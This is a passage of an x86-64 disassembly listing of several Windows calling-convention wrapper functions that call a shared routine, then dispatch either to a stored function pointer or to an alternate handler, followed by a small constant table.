00002f0f: 48 89 cb                   mov rbx, rcx
00002f12: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00002f16: 48 81 ec a0 00 00 00       sub rsp, 0xa0
00002f1d: 48 8b 81 30 01 00 00       mov rax, qword ptr [rcx + 0x130]
00002f24: 48 89 54 24 40             mov qword ptr [rsp + 0x40], rdx
00002f29: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
00002f2e: 4c 89 44 24 48             mov qword ptr [rsp + 0x48], r8
00002f33: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00002f38: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00002f40: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00002f45: 48 c7 44 24 38 02 00 00 00 mov qword ptr [rsp + 0x38], 2
00002f4e: e8 1d eb ff ff             call 0x1a70
00002f53: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00002f57: 85 d2                      test edx, edx
00002f59: 75 1a                      jne 0x2f75
00002f5b: 44 0f b7 83 38 01 00 00    movzx r8d, word ptr [rbx + 0x138]
00002f63: 66 45 85 c0                test r8w, r8w
00002f67: 75 17                      jne 0x2f80
00002f69: 4c 89 ea                   mov rdx, r13
00002f6c: 4c 89 e1                   mov rcx, r12
00002f6f: ff 93 30 01 00 00          call qword ptr [rbx + 0x130]
00002f75: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00002f79: 5b                         pop rbx
00002f7a: 41 5c                      pop r12
00002f7c: 41 5d                      pop r13
00002f7e: 5d                         pop rbp
00002f7f: c3                         ret
00002f80: 4c 8b 8b 40 01 00 00       mov r9, qword ptr [rbx + 0x140]
00002f87: 4c 89 ea                   mov rdx, r13
00002f8a: 4c 89 e1                   mov rcx, r12
00002f8d: e8 bb d0 ff ff             call 0x4d
00002f92: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00002f96: 5b                         pop rbx
00002f97: 41 5c                      pop r12
00002f99: 41 5d                      pop r13
00002f9b: 5d                         pop rbp
00002f9c: c3                         ret
00002f9d: 90                         nop
00002f9e: 90                         nop
00002f9f: 90                         nop
00002fa0: 55                         push rbp
00002fa1: 48 89 e5                   mov rbp, rsp
00002fa4: 41 55                      push r13
00002fa6: 4d 89 c5                   mov r13, r8
00002fa9: 41 54                      push r12
00002fab: 49 89 d4                   mov r12, rdx
00002fae: 57                         push rdi
00002faf: 56                         push rsi
00002fb0: 4c 89 ce                   mov rsi, r9
00002fb3: 53                         push rbx
00002fb4: 48 89 cb                   mov rbx, rcx
00002fb7: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00002fbb: 48 81 ec c0 00 00 00       sub rsp, 0xc0
00002fc2: 48 8b 81 60 01 00 00       mov rax, qword ptr [rcx + 0x160]
00002fc9: 48 8b 7d 30                mov rdi, qword ptr [rbp + 0x30]
00002fcd: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00002fd2: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00002fd7: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00002fdc: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00002fdf: 4c 89 44 24 68             mov qword ptr [rsp + 0x68], r8
00002fe4: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00002fe9: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
00002ff1: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00002ff4: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00002ffc: 48 c7 44 24 58 06 00 00 00 mov qword ptr [rsp + 0x58], 6
00003005: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
0000300a: 48 89 7c 24 78             mov qword ptr [rsp + 0x78], rdi
0000300f: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00003017: e8 54 ea ff ff             call 0x1a70
0000301c: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003020: 85 d2                      test edx, edx
00003022: 75 2c                      jne 0x3050
00003024: 0f b7 83 68 01 00 00       movzx eax, word ptr [rbx + 0x168]
0000302b: 66 85 c0                   test ax, ax
0000302e: 75 30                      jne 0x3060
00003030: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003033: 49 89 f9                   mov r9, rdi
00003036: 49 89 f0                   mov r8, rsi
00003039: 4c 89 ea                   mov rdx, r13
0000303c: 4c 89 e1                   mov rcx, r12
0000303f: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003043: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003046: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
0000304a: ff 93 60 01 00 00          call qword ptr [rbx + 0x160]
00003050: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003054: 5b                         pop rbx
00003055: 5e                         pop rsi
00003056: 5f                         pop rdi
00003057: 41 5c                      pop r12
00003059: 41 5d                      pop r13
0000305b: 5d                         pop rbp
0000305c: c3                         ret
0000305d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003060: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003064: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003067: 49 89 f9                   mov r9, rdi
0000306a: 49 89 f0                   mov r8, rsi
0000306d: 48 8b 93 70 01 00 00       mov rdx, qword ptr [rbx + 0x170]
00003074: 4c 89 e1                   mov rcx, r12
00003077: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
0000307b: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
0000307e: 48 89 54 24 38             mov qword ptr [rsp + 0x38], rdx
00003083: 4c 89 ea                   mov rdx, r13
00003086: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
0000308a: e8 b0 cf ff ff             call 0x3f
0000308f: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003093: 5b                         pop rbx
00003094: 5e                         pop rsi
00003095: 5f                         pop rdi
00003096: 41 5c                      pop r12
00003098: 41 5d                      pop r13
0000309a: 5d                         pop rbp
0000309b: c3                         ret
0000309c: 90                         nop
0000309d: 90                         nop
0000309e: 90                         nop
0000309f: 90                         nop
000030a0: 55                         push rbp
000030a1: 31 c0                      xor eax, eax
000030a3: 48 89 e5                   mov rbp, rsp
000030a6: 41 57                      push r15
000030a8: 41 56                      push r14
000030aa: 49 89 d6                   mov r14, rdx
000030ad: 41 55                      push r13
000030af: 41 54                      push r12
000030b1: 45 89 c4                   mov r12d, r8d
000030b4: 57                         push rdi
000030b5: 56                         push rsi
000030b6: 4c 89 ce                   mov rsi, r9
000030b9: 53                         push rbx
000030ba: 48 89 cb                   mov rbx, rcx
000030bd: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000030c1: 48 81 ec f0 00 00 00       sub rsp, 0xf0
000030c8: 48 8b 51 78                mov rdx, qword ptr [rcx + 0x78]
000030cc: 83 7d 48 01                cmp dword ptr [rbp + 0x48], 1
000030d0: 48 8b 7d 38                mov rdi, qword ptr [rbp + 0x38]
000030d4: 4c 8b 6d 40                mov r13, qword ptr [rbp + 0x40]
000030d8: 0f 94 c0                   sete al
000030db: 4c 8d 44 24 7c             lea r8, [rsp + 0x7c]
000030e0: 4c 8b 7d 58                mov r15, qword ptr [rbp + 0x58]
000030e4: 48 89 94 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdx
000030ec: 48 c1 e0 02                shl rax, 2
000030f0: 48 8d 94 24 80 00 00 00    lea rdx, [rsp + 0x80]
000030f8: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00003100: 48 c7 84 24 88 00 00 00 06 00 00 00 mov qword ptr [rsp + 0x88], 6
0000310c: 48 c7 84 24 90 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x90], 0
00003118: 4c 89 bc 24 98 00 00 00    mov qword ptr [rsp + 0x98], r15
00003120: 48 89 bc 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rdi
00003128: 4c 89 ac 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], r13
00003130: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00003138: 48 c7 84 24 b8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xb8], 0
00003144: e8 27 e9 ff ff             call 0x1a70
00003149: 8b 54 24 7c                mov edx, dword ptr [rsp + 0x7c]
0000314d: 49 89 06                   mov qword ptr [r14], rax
00003150: 85 d2                      test edx, edx
00003152: 74 1c                      je 0x3170
00003154: 48 85 c0                   test rax, rax
00003157: 0f 94 c0                   sete al
0000315a: 0f b6 c0                   movzx eax, al
0000315d: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00003161: 5b                         pop rbx
00003162: 5e                         pop rsi
00003163: 5f                         pop rdi
00003164: 41 5c                      pop r12
00003166: 41 5d                      pop r13
00003168: 41 5e                      pop r14
0000316a: 41 5f                      pop r15
0000316c: 5d                         pop rbp
0000316d: c3                         ret
0000316e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00003170: 0f b7 83 08 01 00 00       movzx eax, word ptr [rbx + 0x108]
00003177: 66 85 c0                   test ax, ax
0000317a: 75 4c                      jne 0x31c8
0000317c: 48 8b 45 68                mov rax, qword ptr [rbp + 0x68]
00003180: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00003185: 49 89 f0                   mov r8, rsi
00003188: 44 89 e2                   mov edx, r12d
0000318b: 4c 89 6c 24 28             mov qword ptr [rsp + 0x28], r13
00003190: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
00003194: 4c 89 f1                   mov rcx, r14
00003197: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
0000319c: 48 8b 45 60                mov rax, qword ptr [rbp + 0x60]
000031a0: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
000031a5: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
000031aa: 48 8b 45 50                mov rax, qword ptr [rbp + 0x50]
000031ae: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
000031b3: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
000031b6: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
000031ba: ff 93 00 01 00 00          call qword ptr [rbx + 0x100]
000031c0: eb 9b                      jmp 0x315d
000031c2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000031c8: 89 44 24 58                mov dword ptr [rsp + 0x58], eax
000031cc: 48 8b 45 68                mov rax, qword ptr [rbp + 0x68]
000031d0: 49 89 f0                   mov r8, rsi
000031d3: 4c 89 f1                   mov rcx, r14
000031d6: 48 8b 93 10 01 00 00       mov rdx, qword ptr [rbx + 0x110]
000031dd: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
000031e1: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
000031e6: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
000031eb: 48 8b 45 60                mov rax, qword ptr [rbp + 0x60]
000031ef: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
000031f4: 44 89 e2                   mov edx, r12d
000031f7: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
000031fc: 48 8b 45 50                mov rax, qword ptr [rbp + 0x50]
00003200: 4c 89 6c 24 28             mov qword ptr [rsp + 0x28], r13
00003205: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
0000320a: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
0000320d: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003212: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003216: e8 2e ce ff ff             call 0x49
0000321b: e9 3d ff ff ff             jmp 0x315d
00003220: 55                         push rbp
00003221: 48 89 e5                   mov rbp, rsp
00003224: 41 55                      push r13
00003226: 4d 89 c5                   mov r13, r8
00003229: 41 54                      push r12
0000322b: 49 89 d4                   mov r12, rdx
0000322e: 53                         push rbx
0000322f: 48 89 cb                   mov rbx, rcx
00003232: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003236: 48 81 ec a0 00 00 00       sub rsp, 0xa0
0000323d: 48 8b 81 88 00 00 00       mov rax, qword ptr [rcx + 0x88]
00003244: 48 89 54 24 40             mov qword ptr [rsp + 0x40], rdx
00003249: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
0000324e: 4c 89 44 24 48             mov qword ptr [rsp + 0x48], r8
00003253: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00003258: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00003260: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00003265: 48 c7 44 24 38 02 00 00 00 mov qword ptr [rsp + 0x38], 2
0000326e: e8 fd e7 ff ff             call 0x1a70
00003273: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00003277: 31 c0                      xor eax, eax
00003279: 85 d2                      test edx, edx
0000327b: 75 1a                      jne 0x3297
0000327d: 44 0f b7 83 c8 01 00 00    movzx r8d, word ptr [rbx + 0x1c8]
00003285: 66 45 85 c0                test r8w, r8w
00003289: 75 1d                      jne 0x32a8
0000328b: 4c 89 ea                   mov rdx, r13
0000328e: 4c 89 e1                   mov rcx, r12
00003291: ff 93 c0 01 00 00          call qword ptr [rbx + 0x1c0]
00003297: 48 8d 65 e8                lea rsp, [rbp - 0x18]
0000329b: 5b                         pop rbx
0000329c: 41 5c                      pop r12
0000329e: 41 5d                      pop r13
000032a0: 5d                         pop rbp
000032a1: c3                         ret
000032a2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000032a8: 4c 8b 8b d0 01 00 00       mov r9, qword ptr [rbx + 0x1d0]
000032af: 4c 89 ea                   mov rdx, r13
000032b2: 4c 89 e1                   mov rcx, r12
000032b5: e8 95 cd ff ff             call 0x4f
000032ba: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000032be: 5b                         pop rbx
000032bf: 41 5c                      pop r12
000032c1: 41 5d                      pop r13
000032c3: 5d                         pop rbp
000032c4: c3                         ret
000032c5: 90                         nop
000032c6: 90                         nop
000032c7: 90                         nop
000032c8: 90                         nop
000032c9: 90                         nop
000032ca: 90                         nop
000032cb: 90                         nop
000032cc: 90                         nop
000032cd: 90                         nop
000032ce: 90                         nop
000032cf: 90                         nop
000032d0: 55                         push rbp
000032d1: 48 89 e5                   mov rbp, rsp
000032d4: 41 55                      push r13
000032d6: 4d 89 c5                   mov r13, r8
000032d9: 41 54                      push r12
000032db: 49 89 d4                   mov r12, rdx
000032de: 57                         push rdi
000032df: 56                         push rsi
000032e0: 4c 89 ce                   mov rsi, r9
000032e3: 53                         push rbx
000032e4: 48 89 cb                   mov rbx, rcx
000032e7: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000032eb: 48 81 ec c0 00 00 00       sub rsp, 0xc0
000032f2: 48 8b 81 48 01 00 00       mov rax, qword ptr [rcx + 0x148]
000032f9: 48 8b 7d 38                mov rdi, qword ptr [rbp + 0x38]
000032fd: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003302: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003307: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
0000330c: 8b 45 30                   mov eax, dword ptr [rbp + 0x30]
0000330f: 4c 89 44 24 68             mov qword ptr [rsp + 0x68], r8
00003314: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003319: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003321: 48 c7 44 24 58 05 00 00 00 mov qword ptr [rsp + 0x58], 5
0000332a: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
0000332f: 48 89 44 24 78             mov qword ptr [rsp + 0x78], rax
00003334: 48 89 bc 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdi
0000333c: e8 2f e7 ff ff             call 0x1a70
00003341: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003345: 85 d2                      test edx, edx
00003347: 75 24                      jne 0x336d
00003349: 0f b7 83 50 01 00 00       movzx eax, word ptr [rbx + 0x150]
00003350: 66 85 c0                   test ax, ax
00003353: 75 2b                      jne 0x3380
00003355: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
0000335a: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
0000335e: 49 89 f0                   mov r8, rsi
00003361: 4c 89 ea                   mov rdx, r13
00003364: 4c 89 e1                   mov rcx, r12
00003367: ff 93 48 01 00 00          call qword ptr [rbx + 0x148]
0000336d: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003371: 5b                         pop rbx
00003372: 5e                         pop rsi
00003373: 5f                         pop rdi
00003374: 41 5c                      pop r12
00003376: 41 5d                      pop r13
00003378: 5d                         pop rbp
00003379: c3                         ret
0000337a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003380: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003385: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00003389: 49 89 f0                   mov r8, rsi
0000338c: 4c 89 e1                   mov rcx, r12
0000338f: 48 8b 93 58 01 00 00       mov rdx, qword ptr [rbx + 0x158]
00003396: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
0000339a: 48 89 54 24 30             mov qword ptr [rsp + 0x30], rdx
0000339f: 4c 89 ea                   mov rdx, r13
000033a2: e8 9c cc ff ff             call 0x43
000033a7: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000033ab: 5b                         pop rbx
000033ac: 5e                         pop rsi
000033ad: 5f                         pop rdi
000033ae: 41 5c                      pop r12
000033b0: 41 5d                      pop r13
000033b2: 5d                         pop rbp
000033b3: c3                         ret
000033b4: 90                         nop
000033b5: 90                         nop
000033b6: 90                         nop
000033b7: 90                         nop
000033b8: 90                         nop
000033b9: 90                         nop
000033ba: 90                         nop
000033bb: 90                         nop
000033bc: 90                         nop
000033bd: 90                         nop
000033be: 90                         nop
000033bf: 90                         nop
000033c0: 48 83 ec 48                sub rsp, 0x48
000033c4: 0f b7 81 f8 01 00 00       movzx eax, word ptr [rcx + 0x1f8]
000033cb: 49 89 d2                   mov r10, rdx
000033ce: 44 89 c2                   mov edx, r8d
000033d1: 4c 8b 5c 24 78             mov r11, qword ptr [rsp + 0x78]
000033d6: 4d 89 c8                   mov r8, r9
000033d9: 44 8b 4c 24 70             mov r9d, dword ptr [rsp + 0x70]
000033de: 66 85 c0                   test ax, ax
000033e1: 75 1d                      jne 0x3400
000033e3: 4c 89 5c 24 70             mov qword ptr [rsp + 0x70], r11
000033e8: 48 8b 81 f0 01 00 00       mov rax, qword ptr [rcx + 0x1f0]
000033ef: 4c 89 d1                   mov rcx, r10
000033f2: 48 83 c4 48                add rsp, 0x48
000033f6: ff e0                      jmp rax
000033f8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003400: 48 8b 89 00 02 00 00       mov rcx, qword ptr [rcx + 0x200]
00003407: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
0000340b: 4c 89 5c 24 20             mov qword ptr [rsp + 0x20], r11
00003410: 48 89 4c 24 30             mov qword ptr [rsp + 0x30], rcx
00003415: 4c 89 d1                   mov rcx, r10
00003418: e8 36 cc ff ff             call 0x53
0000341d: 48 83 c4 48                add rsp, 0x48
00003421: c3                         ret
00003422: 90                         nop
00003423: 90                         nop
00003424: 90                         nop
00003425: 90                         nop
00003426: 90                         nop
00003427: 90                         nop
00003428: 90                         nop
00003429: 90                         nop
0000342a: 90                         nop
0000342b: 90                         nop
0000342c: 90                         nop
0000342d: 90                         nop
0000342e: 90                         nop
0000342f: 90                         nop
00003430: 55                         push rbp
00003431: 48 89 e5                   mov rbp, rsp
00003434: 41 55                      push r13
00003436: 4d 89 c5                   mov r13, r8
00003439: 41 54                      push r12
0000343b: 49 89 d4                   mov r12, rdx
0000343e: 56                         push rsi
0000343f: 4c 89 ce                   mov rsi, r9
00003442: 53                         push rbx
00003443: 48 89 cb                   mov rbx, rcx
00003446: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000344a: 48 81 ec c0 00 00 00       sub rsp, 0xc0
00003451: 48 8b 81 80 00 00 00       mov rax, qword ptr [rcx + 0x80]
00003458: 4c 89 44 24 60             mov qword ptr [rsp + 0x60], r8
0000345d: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003462: 48 89 54 24 68             mov qword ptr [rsp + 0x68], rdx
00003467: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
0000346c: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003474: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00003479: 48 c7 44 24 58 03 00 00 00 mov qword ptr [rsp + 0x58], 3
00003482: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
00003487: e8 e4 e5 ff ff             call 0x1a70
0000348c: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003490: 31 c0                      xor eax, eax
00003492: 85 d2                      test edx, edx
00003494: 75 26                      jne 0x34bc
00003496: 0f b7 83 20 01 00 00       movzx eax, word ptr [rbx + 0x120]
0000349d: 66 85 c0                   test ax, ax
000034a0: 75 2e                      jne 0x34d0
000034a2: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
000034a5: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
000034a9: 49 89 f0                   mov r8, rsi
000034ac: 4c 89 ea                   mov rdx, r13
000034af: 4c 89 e1                   mov rcx, r12
000034b2: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
000034b6: ff 93 18 01 00 00          call qword ptr [rbx + 0x118]
000034bc: 48 8d 65 e0                lea rsp, [rbp - 0x20]
000034c0: 5b                         pop rbx
000034c1: 5e                         pop rsi
000034c2: 41 5c                      pop r12
000034c4: 41 5d                      pop r13
000034c6: 5d                         pop rbp
000034c7: c3                         ret
000034c8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000034d0: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
000034d4: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
000034d7: 49 89 f0                   mov r8, rsi
000034da: 4c 89 e1                   mov rcx, r12
000034dd: 48 8b 93 28 01 00 00       mov rdx, qword ptr [rbx + 0x128]
000034e4: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
000034e8: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
000034ec: 48 89 54 24 30             mov qword ptr [rsp + 0x30], rdx
000034f1: 4c 89 ea                   mov rdx, r13
000034f4: e8 52 cb ff ff             call 0x4b
000034f9: 48 8d 65 e0                lea rsp, [rbp - 0x20]
000034fd: 5b                         pop rbx
000034fe: 5e                         pop rsi
000034ff: 41 5c                      pop r12
00003501: 41 5d                      pop r13
00003503: 5d                         pop rbp
00003504: c3                         ret
00003505: 90                         nop
00003506: 90                         nop
00003507: 90                         nop
00003508: 90                         nop
00003509: 90                         nop
0000350a: 90                         nop
0000350b: 90                         nop
0000350c: 90                         nop
0000350d: 90                         nop
0000350e: 90                         nop
0000350f: 90                         nop
00003510: 55                         push rbp
00003511: 48 89 e5                   mov rbp, rsp
00003514: 41 55                      push r13
00003516: 4d 89 c5                   mov r13, r8
00003519: 41 54                      push r12
0000351b: 49 89 d4                   mov r12, rdx
0000351e: 53                         push rbx
0000351f: 48 89 cb                   mov rbx, rcx
00003522: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003526: 48 81 ec a0 00 00 00       sub rsp, 0xa0
0000352d: 48 8b 81 90 00 00 00       mov rax, qword ptr [rcx + 0x90]
00003534: 48 89 54 24 40             mov qword ptr [rsp + 0x40], rdx
00003539: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
0000353e: 4c 89 44 24 48             mov qword ptr [rsp + 0x48], r8
00003543: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00003548: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00003550: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00003555: 48 c7 44 24 38 02 00 00 00 mov qword ptr [rsp + 0x38], 2
0000355e: e8 0d e5 ff ff             call 0x1a70
00003563: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00003567: 31 c0                      xor eax, eax
00003569: 85 d2                      test edx, edx
0000356b: 75 1a                      jne 0x3587
0000356d: 44 0f b7 83 e0 01 00 00    movzx r8d, word ptr [rbx + 0x1e0]
00003575: 66 45 85 c0                test r8w, r8w
00003579: 75 1d                      jne 0x3598
0000357b: 4c 89 ea                   mov rdx, r13
0000357e: 4c 89 e1                   mov rcx, r12
00003581: ff 93 d8 01 00 00          call qword ptr [rbx + 0x1d8]
00003587: 48 8d 65 e8                lea rsp, [rbp - 0x18]
0000358b: 5b                         pop rbx
0000358c: 41 5c                      pop r12
0000358e: 41 5d                      pop r13
00003590: 5d                         pop rbp
00003591: c3                         ret
00003592: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003598: 4c 8b 8b e8 01 00 00       mov r9, qword ptr [rbx + 0x1e8]
0000359f: 4c 89 ea                   mov rdx, r13
000035a2: 4c 89 e1                   mov rcx, r12
000035a5: e8 a7 ca ff ff             call 0x51
000035aa: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000035ae: 5b                         pop rbx
000035af: 41 5c                      pop r12
000035b1: 41 5d                      pop r13
000035b3: 5d                         pop rbp
000035b4: c3                         ret
000035b5: 90                         nop
000035b6: 90                         nop
000035b7: 90                         nop
000035b8: 90                         nop
000035b9: 90                         nop
000035ba: 90                         nop
000035bb: 90                         nop
000035bc: 90                         nop
000035bd: 90                         nop
000035be: 90                         nop
000035bf: 90                         nop

; --- trailing constant table at 0x35c0 (32 bytes) ---
000035c0: ff ff ff ff ff ff ff ff 00 00 00 00 00 00 00 00
000035d0: ff ff ff ff ff ff ff ff 00 00 00 00 00 00 00 00
